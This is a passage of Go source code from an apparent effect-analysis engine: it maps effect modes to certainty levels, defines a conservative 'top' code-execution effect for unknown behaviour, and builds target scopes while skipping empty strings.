	case engine.ModeConditional:
		return engine.CertaintyPossible
	case engine.ModeTransitive, engine.ModeAmbient:
		return engine.CertaintyLikely
	default:
		return engine.CertaintyCertain
	}
}

// topEffect is the conservative ⊤ effect: code execution over the any-target
// scope. Executing arbitrary code can do anything, so this is the sound
// stand-in for "the effects are unknown".
func topEffect(mode engine.EffectMode) engine.Effect {
	return effectOf(engine.KindCodeExec, engine.ScopeTop(), mode, false)
}

// scopeOf returns ScopeOf(targets) or ⊥ when there are none.
func scopeOf(targets ...string) engine.Scope {
	nonEmpty := targets[:0:0]
	for _, t := range targets {
		if t != "" {
			nonEmpty = append(nonEmpty, t)
		}
	}
	if len(nonEmpty) == 0 {
		return engine.ScopeBottom()
	}
	return engine.ScopeOf(nonEmpty...)
}
